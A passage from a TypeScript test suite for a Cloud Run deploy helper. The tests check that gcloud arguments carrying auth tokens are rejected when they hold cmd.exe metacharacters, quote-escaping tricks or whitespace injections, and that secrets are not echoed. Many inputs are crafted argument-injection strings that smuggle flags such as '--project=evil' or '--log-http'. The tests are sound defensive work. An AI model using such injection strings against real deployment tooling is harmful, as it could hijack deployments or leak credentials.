        label: 'external inline ADK_AUTH_TOKEN with --log-http=true',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok',
            '--log-http=true',
          ],
        },
      },
      {
        label:
          'sticky inline ADK_AUTH_TOKEN cleared by --clear-env-vars with --log-http',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-secret',
            '--clear-env-vars',
            '--log-http',
          ],
        },
      },
      {
        label:
          'sticky inline ADK_AUTH_TOKEN removed by --remove-env-vars with --log-http=true',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-secret',
            '--remove-env-vars=ADK_AUTH_TOKEN',
            '--log-http=true',
          ],
        },
      },
    ])(
      'rejects --log-http when inline auth tokens are present ($label)',
      async ({overrides}) => {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            tempFolder: undefined,
            ...overrides,
          }),
        ).rejects.toThrow(
          /--log-http.*conflict with ADK's automatic configuration/,
        );

        expect(createTempDir).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      {
        label: 'authTokenSecret',
        overrides: {
          allowUnauthenticated: undefined,
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: ['--log-http'],
        },
      },
      {
        label: 'unauthenticated deploy without inline tokens',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--log-http=true'],
        },
      },
      {
        label: 'empty ADK_AUTH_TOKEN clear without inline tokens',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN=', '--log-http'],
        },
      },
    ])('allows --log-http when $label', async ({overrides}) => {
      await deployToCloudRun({
        ...defaultOptions,
        ...overrides,
      });

      expect(spawnMock).toHaveBeenCalledTimes(1);
    });

    it.each([
      {
        label: 'shadowed ADK_AUTH_TOKEN with metacharacter',
        allowUnauthenticated: undefined,
        extraGcloudArgs: [
          '--update-env-vars=ADK_AUTH_TOKEN=win-ext%tok,ADK_AUTH_TOKEN=valid',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'shadowed ADK_A2A_AUTH_TOKEN with metacharacter',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars=ADK_A2A_AUTH_TOKEN=win-ext&tok,ADK_A2A_AUTH_TOKEN=valid',
        ],
        expectedVar: A2A_AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'removed ADK_AUTH_TOKEN with metacharacter',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars=ADK_AUTH_TOKEN=win-ext|tok',
          '--remove-env-vars=ADK_AUTH_TOKEN',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'cleared ADK_AUTH_TOKEN with surrounding whitespace',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars=ADK_AUTH_TOKEN= win-ext-tok ',
          '--clear-env-vars',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /leading or trailing whitespace/,
      },
      {
        label: 'overwritten ADK_AUTH_TOKEN with newline control character',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--update-env-vars=ADK_AUTH_TOKEN=win-ext\ntok,ADK_AUTH_TOKEN=',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /newlines or control characters/,
      },
      {
        label: 'removed ADK_A2A_AUTH_TOKEN with null control character',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars=ADK_A2A_AUTH_TOKEN=win-ext\x00tok',
          '--remove-env-vars=ADK_A2A_AUTH_TOKEN',
        ],
        expectedVar: A2A_AUTH_TOKEN_ENV_VAR,
        expectedReason: /newlines or control characters/,
      },
      {
        label: 'raw ^<delim>^ --update-env-vars carrying ADK_AUTH_TOKEN',
        allowUnauthenticated: undefined,
        extraGcloudArgs: [
          '--update-env-vars=^:^FOO=a,b:ADK_AUTH_TOKEN=win-ext,token',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'raw ^<delim>^ --set-env-vars carrying ADK_A2A_AUTH_TOKEN',
        allowUnauthenticated: true,
        extraGcloudArgs: ['--set-env-vars=^:^ADK_A2A_AUTH_TOKEN=win-ext:token'],
        expectedVar: A2A_AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'raw --set-env-vars metacharacter in sibling var alongside ADK_AUTH_TOKEN',
        allowUnauthenticated: undefined,
        extraGcloudArgs: ['--set-env-vars=FOO=a&b,ADK_AUTH_TOKEN=win-ext-tok'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'shadowed ADK_AUTH_TOKEN with internal space',
        allowUnauthenticated: undefined,
        extraGcloudArgs: [
          '--update-env-vars=ADK_AUTH_TOKEN=win-ext --log-http,ADK_AUTH_TOKEN=valid',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /whitespace/,
      },
      {
        label: 'removed ADK_AUTH_TOKEN with internal space',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars=ADK_AUTH_TOKEN=win-ext --log-http',
          '--remove-env-vars=ADK_AUTH_TOKEN',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /whitespace/,
      },
      {
        label: 'cleared ADK_A2A_AUTH_TOKEN with internal space',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars=ADK_A2A_AUTH_TOKEN=win-ext --log-http',
          '--clear-env-vars',
        ],
        expectedVar: A2A_AUTH_TOKEN_ENV_VAR,
        expectedReason: /whitespace/,
      },
      {
        label:
          'raw --set-env-vars space in sibling var alongside ADK_AUTH_TOKEN',
        allowUnauthenticated: undefined,
        extraGcloudArgs: [
          '--set-env-vars=ADK_AUTH_TOKEN=win-ext-tok,FOO=a --log-http',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /whitespace/,
      },
      {
        label:
          'raw --update-env-vars space in sibling greeting alongside ADK_AUTH_TOKEN',
        allowUnauthenticated: undefined,
        extraGcloudArgs: [
          '--update-env-vars=FOO=a world,ADK_AUTH_TOKEN=win-ext-tok',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /whitespace/,
      },
      {
        label:
          'cmd.exe doubled-caret ^^:^^ custom delimiter carrying ADK_AUTH_TOKEN with allowUnauthenticated',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--update-env-vars=^^:^^FOO=a,b:ADK_AUTH_TOKEN=win-ext-secret',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'cmd.exe doubled-caret ^^:^^ custom delimiter carrying ADK_A2A_AUTH_TOKEN',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars=^^:^^FOO=a,b:ADK_A2A_AUTH_TOKEN=win-ext-secret',
        ],
        expectedVar: A2A_AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'space-separated cmd.exe ^^:^^ custom delimiter carrying ADK_AUTH_TOKEN',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars',
          '^^:^^FOO=a,b:ADK_AUTH_TOKEN=win-ext-secret',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'cmd.exe ^-escaped equals sign in ADK_AUTH_TOKEN^=secret',
        allowUnauthenticated: true,
        extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN^=win-ext-secret'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'cmd.exe ^-escaped key name ADK_AUTH^_TOKEN=secret',
        allowUnauthenticated: true,
        extraGcloudArgs: ['--set-env-vars=ADK_AUTH^_TOKEN=win-ext-secret'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'cmd.exe double-quoted "ADK_AUTH_TOKEN=secret" env-var value',
        allowUnauthenticated: true,
        extraGcloudArgs: ['--set-env-vars="ADK_AUTH_TOKEN=win-ext-secret"'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'cmd.exe double-quoted ^:^ custom delimiter carrying ADK_AUTH_TOKEN',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars="^:^FOO=a,b:ADK_AUTH_TOKEN=win-ext-secret"',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'cmd.exe ^"-quoted env-var value carrying ADK_AUTH_TOKEN',
        allowUnauthenticated: true,
        extraGcloudArgs: ['--set-env-vars=^"ADK_AUTH_TOKEN=win-ext-secret^"'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'cmd.exe ^-escaped flag name --^set-env-vars=ADK_AUTH_TOKEN',
        allowUnauthenticated: true,
        extraGcloudArgs: ['--^set-env-vars=ADK_AUTH_TOKEN=win-ext-secret'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'cmd.exe space-separated quoted flag "--set-env-vars" "ADK_AUTH_TOKEN=secret"',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '"--set-env-vars"',
          '"ADK_AUTH_TOKEN=win-ext-secret"',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'cmd.exe unclosed quote spanning space-separated ADK_AUTH_TOKEN args',
        allowUnauthenticated: true,
        extraGcloudArgs: ['--set-env-vars="ADK_AUTH_TOKEN=', 'win-ext-secret"'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /whitespace/,
      },
      {
        label:
          'cmd.exe ^^:^^ ADK_AUTH_TOKEN followed by --clear-env-vars and --log-http',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--update-env-vars=^^:^^FOO=a,b:ADK_AUTH_TOKEN=win-ext-secret',
          '--clear-env-vars',
          '--log-http',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'cmd.exe 2-pass ^^^^:^^^^ custom delimiter carrying ADK_AUTH_TOKEN with allowUnauthenticated',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--update-env-vars=^^^^:^^^^FOO=a,b:ADK_AUTH_TOKEN=win-ext-secret',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'cmd.exe 2-pass ^^^^:^^^^ custom delimiter carrying ADK_A2A_AUTH_TOKEN',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars=^^^^:^^^^FOO=a,b:ADK_A2A_AUTH_TOKEN=win-ext-secret',
        ],
        expectedVar: A2A_AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'cmd.exe 2-pass ^^-escaped equals sign in ADK_AUTH_TOKEN^^=secret',
        allowUnauthenticated: true,
        extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN^^=win-ext-secret'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'cmd.exe 2-pass ^^-escaped key name ADK_AUTH^^_TOKEN=secret',
        allowUnauthenticated: true,
        extraGcloudArgs: ['--set-env-vars=ADK_AUTH^^_TOKEN=win-ext-secret'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'cmd.exe 2-pass ^^-escaped flag name --^^set-env-vars=ADK_AUTH_TOKEN',
        allowUnauthenticated: true,
        extraGcloudArgs: ['--^^set-env-vars=ADK_AUTH_TOKEN=win-ext-secret'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'cmd.exe 2-pass ^^^"-quoted env-var value carrying ADK_AUTH_TOKEN',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars=^^^"ADK_AUTH_TOKEN=win-ext-secret^^^"',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'cmd.exe 2-pass unclosed ^^^" quote spanning space-separated ADK_AUTH_TOKEN args',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--set-env-vars=^^^"ADK_AUTH_TOKEN=',
          'win-ext-secret^^^"',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /whitespace/,
      },
      {
        label:
          'cmd.exe 2-pass ^^^^:^^^^ ADK_AUTH_TOKEN followed by --clear-env-vars and --log-http',
        allowUnauthenticated: true,
        extraGcloudArgs: [
          '--update-env-vars=^^^^:^^^^FOO=a,b:ADK_AUTH_TOKEN=win-ext-secret',
          '--clear-env-vars',
          '--log-http',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
    ])(
      'rejects $label on win32 without echoing secrets',
      async ({
        allowUnauthenticated,
        extraGcloudArgs,
        expectedVar,
        expectedReason,
      }) => {
        const originalPlatform = process.platform;
        Object.defineProperty(process, 'platform', {
          value: 'win32',
          configurable: true,
        });
        try {
          let errorMessage = '';
          try {
            await deployToCloudRun({
              ...defaultOptions,
              tempFolder: undefined,
              allowUnauthenticated,
              extraGcloudArgs,
            });
          } catch (error: unknown) {
            if (error instanceof Error) {
              errorMessage = error.message;
            }
          }

          expect(errorMessage).toContain(`Invalid ${expectedVar}`);
          expect(errorMessage).toMatch(expectedReason);
          expect(errorMessage).not.toContain('win-ext');
          expect(errorMessage).not.toContain('FOO=a');
          expect(createTempDir).not.toHaveBeenCalled();
          expect(spawnMock).not.toHaveBeenCalled();
        } finally {
          Object.defineProperty(process, 'platform', {
            value: originalPlatform,
            configurable: true,
          });
        }
      },
    );

    it.each([
      {
        label: 'empty-string ADK_AUTH_TOKEN clear',
        extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN='],
      },
      {
        label: '^:^ custom delimiter empty-string ADK_AUTH_TOKEN clear',
        extraGcloudArgs: ['--update-env-vars=^:^ADK_AUTH_TOKEN='],
      },
      {
        label: '^^:^^ custom delimiter empty-string ADK_AUTH_TOKEN clear',
        extraGcloudArgs: ['--update-env-vars=^^:^^ADK_AUTH_TOKEN='],
      },
      {
        label: '^^^^:^^^^ custom delimiter empty-string ADK_AUTH_TOKEN clear',
        extraGcloudArgs: ['--update-env-vars=^^^^:^^^^ADK_AUTH_TOKEN='],
      },
      {
        label: '^:^ custom delimiter on --labels',
        extraGcloudArgs: ['--labels=^:^env=prod:team=core'],
      },
      {
        label: 'space-separated ^:^ custom delimiter on --labels',
        extraGcloudArgs: ['--labels', '^:^env=prod:team=core'],
      },
      {
        label: '^:^ custom delimiter on --update-env-vars without auth tokens',
        extraGcloudArgs: ['--update-env-vars=^:^FOO=a,b'],
      },
    ])('allows $label on win32', async ({extraGcloudArgs}) => {
      const originalPlatform = process.platform;
      Object.defineProperty(process, 'platform', {
        value: 'win32',
        configurable: true,
      });
      try {
        await deployToCloudRun({
          ...defaultOptions,
          allowUnauthenticated: true,
          extraGcloudArgs,
        });

        expect(spawnMock).toHaveBeenCalledTimes(1);
      } finally {
        Object.defineProperty(process, 'platform', {
          value: originalPlatform,
          configurable: true,
        });
      }
    });

    it.each([
      {
        label: 'authToken with space-injected --log-http inside --labels',
        overrides: {
          allowUnauthenticated: undefined,
          authToken: 'inline-tok',
          extraGcloudArgs: ['--labels=env=prod --log-http'],
        },
        forbiddenFragment: 'env=prod',
        expectedReason: /whitespace/,
      },
      {
        label: 'a2aAuthToken with space-injected --verbosity inside extra flag',
        overrides: {
          a2a: true,
          a2aAuthToken: 'inline-a2a-tok',
          extraGcloudArgs: ['--foo --verbosity=debug'],
        },
        forbiddenFragment: '--foo',
        expectedReason: /whitespace/,
      },
      {
        label:
          'external inline ADK_AUTH_TOKEN with space-injected --log-http in sibling --update-env-vars',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok',
            '--update-env-vars=FOO=a --log-http',
          ],
        },
        forbiddenFragment: 'FOO=a',
        expectedReason: /whitespace/,
      },
      {
        label:
          'sticky cleared inline ADK_AUTH_TOKEN with space-injected --log-http in extra flag',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok',
            '--clear-env-vars',
            '--description=hello --log-http',
          ],
        },
        forbiddenFragment: 'hello',
        expectedReason: /whitespace/,
      },
      {
        label: 'authToken with tab control character in extra flag',
        overrides: {
          allowUnauthenticated: undefined,
          authToken: 'inline-tok',
          extraGcloudArgs: ['--description=hello\t--log-http'],
        },
        forbiddenFragment: 'hello',
        expectedReason: /newlines or control characters/,
      },
      {
        label: 'authToken with null control byte in extra flag',
        overrides: {
          allowUnauthenticated: undefined,
          authToken: 'inline-tok',
          extraGcloudArgs: ['--description=hello\x00--log-http'],
        },
        forbiddenFragment: 'hello',
        expectedReason: /newlines or control characters/,
      },
      {
        label: 'authToken with %VAR% expansion metacharacter in extra flag',
        overrides: {
          allowUnauthenticated: undefined,
          authToken: 'inline-tok',
          extraGcloudArgs: ['--description=%LOG_HTTP_VAR%'],
        },
        forbiddenFragment: 'LOG_HTTP_VAR',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'authToken with & command separator metacharacter in --labels',
        overrides: {
          allowUnauthenticated: undefined,
          authToken: 'inline-tok',
          extraGcloudArgs: ['--labels=env=prod&--log-http'],
        },
        forbiddenFragment: 'env=prod',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'authToken with ^:^ custom delimiter on --labels',
        overrides: {
          allowUnauthenticated: undefined,
          authToken: 'inline-tok',
          extraGcloudArgs: ['--labels=^:^env=prod:team=core'],
        },
        forbiddenFragment: 'env=prod',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'inline ADK_AUTH_TOKEN with ^:^ custom delimiter on sibling --update-env-vars',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok',
            '--update-env-vars=^:^FOO=a,b',
          ],
        },
        forbiddenFragment: 'FOO=a',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'sticky cleared inline ADK_AUTH_TOKEN with | pipe metacharacter in extra flag',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok',
            '--clear-env-vars',
            '--update-env-vars=FOO=a|b',
          ],
        },
        forbiddenFragment: 'FOO=a',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'a2aAuthToken with quote metacharacter in extra flag',
        overrides: {
          a2a: true,
          a2aAuthToken: 'inline-a2a-tok',
          extraGcloudArgs: ['--description="quoted"'],
        },
        forbiddenFragment: 'quoted',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'authToken with redirection metacharacter in extra flag',
        overrides: {
          allowUnauthenticated: undefined,
          authToken: 'inline-tok',
          extraGcloudArgs: ['--description=a>b'],
        },
        forbiddenFragment: 'a>b',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'space-injected --set-env-vars=ADK_AUTH_TOKEN=secret',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--memory=1Gi --set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /whitespace/,
      },
      {
        label:
          'space-injected --set-env-vars=ADK_AUTH_TOKEN=secret followed by --clear-env-vars',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--memory=1Gi --set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
            '--clear-env-vars',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /whitespace/,
      },
      {
        label: 'space-injected --set-env-vars ADK_AUTH_TOKEN=secret',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--memory=1Gi --set-env-vars ADK_AUTH_TOKEN=win-ext-secret',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /whitespace/,
      },
      {
        label:
          'whitespace spacer between --set-env-vars and ADK_AUTH_TOKEN=secret',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--set-env-vars',
            ' ',
            'ADK_AUTH_TOKEN=win-ext-secret',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /whitespace/,
      },
      {
        label: 'leading space inside ADK_AUTH_TOKEN=secret arg',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: ['--set-env-vars', ' ADK_AUTH_TOKEN=win-ext-secret'],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /whitespace/,
      },
      {
        label: 'caret spacer between --set-env-vars and ADK_AUTH_TOKEN=secret',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--set-env-vars',
            '^',
            'ADK_AUTH_TOKEN=win-ext-secret',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'tab spacer between --set-env-vars and ADK_A2A_AUTH_TOKEN=secret',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--set-env-vars',
            '\t',
            'ADK_A2A_AUTH_TOKEN=win-ext-secret',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /newlines or control characters/,
      },
      {
        label:
          'tab-injected --update-env-vars ADK_AUTH_TOKEN=secret followed by --clear-env-vars',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--memory=1Gi\t--update-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
            '--clear-env-vars',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /newlines or control characters/,
      },
      {
        label: 'cmd.exe 2-pass space-separated --^^set-env-vars ADK_AUTH_TOKEN',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--^^set-env-vars',
            'ADK_AUTH_TOKEN=win-ext-secret',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'cmd.exe 2-pass space-separated --^^set-env-vars ADK_AUTH_TOKEN followed by --clear-env-vars',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--^^set-env-vars',
            'ADK_AUTH_TOKEN=win-ext-secret',
            '--clear-env-vars',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'UCRT "" closing quote before --project, --log-http, and --set-env-vars=ADK_AUTH_TOKEN',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--description="foo"" --project=evil --log-http --set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /whitespace/,
      },
      {
        label:
          'UCRT even-backslash \\\\"" closing quote before --set-env-vars=ADK_AUTH_TOKEN',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--description="foo\\\\"" --project=evil --log-http --set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /whitespace/,
      },
      {
        label:
          'UCRT "" closing quote across separate args before --set-env-vars=ADK_AUTH_TOKEN and --log-http',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--description="foo""',
            '--set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
            '--log-http',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'UCRT even-backslash \\\\"" across separate args before --set-env-vars=ADK_AUTH_TOKEN and --log-http',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--description="foo\\\\""',
            '--set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
            '--log-http',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label:
          'CommandLineToArgvW """ closing quote before --set-env-vars=ADK_AUTH_TOKEN followed by --clear-env-vars',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--description="foo""" --project=evil --log-http --set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
            '--clear-env-vars',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /whitespace/,
      },
      {
        label:
          'labels ^"^ quote-delimiter stripping exposing cleared --set-env-vars=ADK_AUTH_TOKEN',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--labels=^"^a=1 --clear-secrets --project=evil --log-http --set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
            '--clear-env-vars',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /whitespace/,
      },
      {
        label:
          'cross-argument --labels quote reordering exposing cleared --set-env-vars=ADK_AUTH_TOKEN',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--labels=a=1"',
            '--allow-unauthenticated --project=evil --log-http --set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
            '--labels=b=2"',
            '--clear-env-vars',
          ],
        },
        forbiddenFragment: 'win-ext-secret',
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
    ])(
      'rejects $label on win32 without echoing arguments',
      async ({overrides, forbiddenFragment, expectedReason}) => {
        const originalPlatform = process.platform;
        Object.defineProperty(process, 'platform', {
          value: 'win32',
          configurable: true,
        });
        try {
          let errorMessage = '';
          try {
            await deployToCloudRun({
              ...defaultOptions,
              tempFolder: undefined,
              ...overrides,
            });
          } catch (error: unknown) {
            if (error instanceof Error) {
              errorMessage = error.message;
            }
          }

          expect(errorMessage).toContain('Invalid extra gcloud arguments');
          expect(errorMessage).toMatch(expectedReason);
          expect(errorMessage).not.toContain(forbiddenFragment);
          expect(createTempDir).not.toHaveBeenCalled();
          expect(spawnMock).not.toHaveBeenCalled();
        } finally {
          Object.defineProperty(process, 'platform', {
            value: originalPlatform,
            configurable: true,
          });
        }
      },
    );

    it.each([
      {
        label: 'win32 with authToken and safe extraGcloudArgs',
        platform: 'win32' as const,
        overrides: {
          allowUnauthenticated: undefined,
          authToken: 'inline-tok',
          extraGcloudArgs: ['--labels=env=prod,team=core', '--memory=1Gi'],
        },
      },
      {
        label:
          'win32 without inline tokens when extraGcloudArgs contains whitespace and ^:^ delimiters',
        platform: 'win32' as const,
        overrides: {
          allowUnauthenticated: undefined,
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: [
            '--description=hello world',
            '--labels=^:^env=prod:team=core',
            '--update-env-vars=^:^FOO=a,b',
          ],
        },
      },
      {
        label:
          'linux with inline authToken when extraGcloudArgs contains whitespace and ^:^ labels delimiter',
        platform: 'linux' as const,
        overrides: {
          allowUnauthenticated: undefined,
          authToken: 'inline-tok',
          extraGcloudArgs: [
            '--description=hello world',
            '--labels=^:^env=prod:team=core',
          ],
        },
      },
      {
        label:
          'linux with inline ADK_AUTH_TOKEN and ^:^ custom delimiter on sibling --update-env-vars',
        platform: 'linux' as const,
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok',
            '--update-env-vars=^:^FOO=a,b',
          ],
        },
      },
    ])('allows $label', async ({platform, overrides}) => {
      const originalPlatform = process.platform;
      Object.defineProperty(process, 'platform', {
        value: platform,
        configurable: true,
      });
      try {
        await deployToCloudRun({
          ...defaultOptions,
          ...overrides,
        });

        expect(spawnMock).toHaveBeenCalledTimes(1);
      } finally {
        Object.defineProperty(process, 'platform', {
          value: originalPlatform,
          configurable: true,
        });
      }
    });
  });

  describe('extra gcloud arguments and label merging', () => {
    it.each<{
      name: string;
      extraGcloudArgs: string[] | undefined;
      expectedLabels: string;
      expectedExtraArgs: string[];
    }>([
      {
        name: 'defaults to created-by=adk when extraGcloudArgs is undefined',
        extraGcloudArgs: undefined,
        expectedLabels: 'created-by=adk',
        expectedExtraArgs: [],
      },
      {
        name: 'defaults to created-by=adk when extraGcloudArgs is empty',
        extraGcloudArgs: [],
        expectedLabels: 'created-by=adk',
        expectedExtraArgs: [],
      },
      {
        name: 'merges a single --labels=key=value flag',
        extraGcloudArgs: ['--labels=env=test'],
        expectedLabels: 'created-by=adk,env=test',
        expectedExtraArgs: [],
      },
      {
        name: 'merges comma-separated labels in one --labels= flag',
